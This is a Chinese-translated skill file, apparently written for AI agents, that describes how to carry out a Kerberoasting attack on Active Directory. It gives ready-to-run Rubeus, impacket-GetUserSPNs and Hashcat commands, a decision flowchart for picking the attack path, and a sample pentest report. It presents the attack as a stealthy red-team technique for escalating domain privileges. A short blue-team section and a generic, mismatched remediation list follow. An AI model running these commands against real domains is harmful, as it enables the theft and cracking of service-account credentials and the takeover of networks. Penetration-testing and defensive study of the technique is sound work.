---
name: active-directory-kerberoasting
title: Active Directory Kerberoasting
description: 执行 Kerberoasting 攻击，提取并系统性地破解 Active Directory 环境中服务主体名称（SPN）账户的 NTLM 哈希。使用 Rubeus、Impacket（GetUserSPNs）和 Hashcat 等工具实现域权限提升。域：网络安全
platforms: [all]
severity_hint: 按实际影响评估（原难度：intermediate）
tags: [active-directory, kerberos, kerberoasting, rubeus, impacket, privilege-escalation]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/network/active-directory-kerberoasting/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# Active Directory Kerberoasting

## 使用场景
- 在获取 Active Directory 环境中*任意*标准用户凭据之后立即使用。
- 静默获取高权限服务账户（例如 SQL Server 管理员、IIS 管理员、运行服务的域管理员）的密码哈希。
- 当红队行动需要严格隐蔽时；Kerberoasting 不需要任何提升的权限，并且对标准检测系统几乎不产生任何网络异常。


## 前置条件
- 对目标子网的网络访问（VPN、跳板或直接连接）
- 已安装 Nmap 及相关网络扫描工具
- 理解 TCP/IP、常见协议与网络分段
- 攻击机上的 root/admin 权限，用于原始套接字操作

## 工作流程

### 阶段 1：理解机制

```text
# 概念：在 Windows Kerberos 中，服务（如 SQL）通过服务主体名称（SPN）注册。
# 当用户想要访问某个服务时，会向域控制器请求服务票据（TGS）。

# 漏洞：域控制器使用运行该服务的*服务账户*的
# NTLM 密码哈希来加密 TGS 票据的一部分。
# 任何已认证用户都可以为域内任何已注册服务请求 TGS 票据。
# 请求之后，攻击者从内存中提取包含加密密码哈希的票据，
# 并使用 Hashcat 离线破解。
```

### 阶段 2：通过 Rubeus 执行（Windows / C#）

```powershell
# 概念：在已沦陷的 Windows 工作站上使用 Rubeus 从内存中完美执行 Kerberoasting。

# 1. 执行 Rubeus，通过 LDAP 查询所有带 SPN 的账户，为它们请求 TGS 票据，
# 并将输出直接格式化为 Hashcat 可用格式。
.\Rubeus.exe kerberoast /outfile:hashes.txt

# Rubeus 输出格式专门化的哈希，类似：
# $krb5tgs$23$*service_account$DOMAIN.LOCAL$spn_string*$<hexadecimal_hash>

# 2. 将 `hashes.txt` 外带到攻击者的破解机。
```

### 阶段 3：通过 Impacket 执行（Linux / 远程）

```bash
# 概念：从接入企业网络的未授权 Kali Linux 机器上执行 Kerberoasting，
# 使用从用户处钓鱼获得的合法凭据。

# 1. 向 Impacket 的 GetUserSPNs.py 提供域、用户名和密码。
# 该脚本会将 TGS 票据输出到文件。
impacket-GetUserSPNs -request -dc-ip 192.168.1.100 CORP.LOCAL/jdoe:Password123! -outputfile hashes.txt

# 注意：有时先列出 SPN 以锁定高价值账户会很有用：
impacket-GetUserSPNs -dc-ip 192.168.1.100 CORP.LOCAL/jdoe:Password123!
```

### 阶段 4：离线密码破解（Hashcat）

```bash
# 概念：你无法用服务票据进行“传递票据”。你必须破解加密，
# 才能获得服务账户的明文密码。

# 1. 将 `hashes.txt` 传输到 GPU 优化的破解机。
# 2. 执行 hashcat，目标为 Kerberos 5 TGS-REP etype 23（哈希类型 13100）
hashcat -m 13100 -a 0 hashes.txt /usr/share/wordlists/rockyou.txt -O

# 3. 成功：如果服务账户密码较弱（例如 "Summer2023!"），Hashcat 会破解
# RC4 加密，从而得到密码。
# 4. 影响：攻击者现在可以完美冒充该服务账户，而该账户通常是本地管理员或域管理员。
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[Compromise low-level AD user] --> B{Attacking from Windows endpoint?}
    B -->|Yes| C[Execute `Rubeus kerberoast` from memory]
    B -->|No (Kali/Proxy)| D[Execute `impacket-GetUserSPNs` remotely]
    C --> E[Extract TGS Tickets]
    D --> E
    E --> F[Crack offline using Hashcat -m 13100]
    F --> G{Is password cracked?}
    G -->|Yes| H[Pivot into network acting as Highly Privileged Service Account]
    G -->|No| I[Attempt to crack with custom enterprise wordlist/rules or perform AS-REP Roasting]
```

## 🔵 蓝队检测与防御
- **强制使用复杂密码（托管服务账户）**：抵御离线密码学破解的唯一防御就是超长、复杂的密码。将所有服务账户迁移到组托管服务账户（gMSA），它会自动生成并轮换 120 字符的随机密码，从数学上无法被 Hashcat 破解。
- **实施 AES 加密（Etype 18）**：较旧的域默认对 TGS 票据使用 RC4（Etype 23）加密，在 GPU 上破解速度呈指数级加快。确保域功能级别对 Kerberos 票据强制使用 AES-256，从而大幅拖慢暴力破解尝试。
- **蜜罐 SPN（欺骗技术）**：创建一个带 SPN 的假服务账户（例如 `SQL-Backup-Admin`），但为其分配一个超长、无法破解的密码。由于没有合法服务使用该 SPN，*唯一*会为它请求 TGS 的时刻就是 Kerberoasting 扫描期间。创建一个告警，在请求该特定票据的瞬间触发。

## 关键概念
| 概念 | 描述 |
|---------|-------------|
| Kerberos | Microsoft Active Directory 使用的默认网络认证协议，依赖票据而非传输原始密码 |
| SPN | 服务主体名称（Service Principal Name）；服务实例的唯一标识符。Kerberos 认证使用 SPN 将服务实例与服务登录账户关联 |
| TGS | 服务票据授予（Ticket Granting Service）；由域控制器提供的票据，允许用户与网络上的特定服务交互 |
| RC4（Etype 23） | 一种过时的加密算法，在历史遗留的 Active Directory 部署中被大量使用，极易受到现代 GPU 的快速离线暴力破解 |

## 输出格式
```
渗透测试报告：通过 Kerberoasting 实现域权限提升
======================================================================
战术：凭据访问（T1558.003）
严重程度：严重（CVSS 8.8）
目标：`CORP_SQL_SVC` 服务账户

描述：
在使用标准域用户凭据（`jdoe`）进行内部网络枚举期间，对 Active Directory 域控制器执行了 Kerberoasting 攻击。

攻击者通过 LDAP 查询拥有服务主体名称（SPN）的 Active Directory 账户，并系统性地为每个识别出的服务请求服务票据（TGS）。

`CORP_SQL_SVC` 账户的 TGS 票据（使用 RC4/Etype 23 加密）被离线保存，并使用 Hashcat 进行字典暴力破解。该服务账户使用了较弱且可预测的密码（`CompanyDatabase1!`），在 14 分钟内被成功破解。

复现步骤：
1. 使用 Impacket 向域控制器进行认证。
2. 执行 `impacket-GetUserSPNs CORP.LOCAL/jdoe:Password1 -request -outputfile hashes.txt`。
3. 将 `hashes.txt` 传输到破解基础设施。
4. 执行 `hashcat -m 13100 hashes.txt rockyou.txt`。
5. 恢复明文凭据：`CompanyDatabase1!`。
6. 使用被窃取的凭据通过 WinRM 向主数据库服务器进行认证。

影响：
`CORP_SQL_SVC` 账户在整个数据库子网拥有本地管理员权限，导致一个低权限域用户完全沦陷了所有财务数据库基础设施。
```

## 🛡️ 修复与缓解策略
- **输入验证：** 对所有输入进行净化并严格进行类型检查。
- **最小权限：** 限制组件的执行边界。


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- Harmj0y：[Kerberoasting Without Mimikatz](https://www.harmj0y.net/blog/powershell/kerberoasting-without-mimikatz/)
- Ired.team：[Kerberoasting](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/t1208-kerberoasting)
- Microsoft Security：[Group Managed Service Accounts Overview](https://learn.microsoft.com/en-us/windows-server/security/group-managed-service-accounts/group-managed-service-accounts-overview)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/network/active-directory-kerberoasting/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
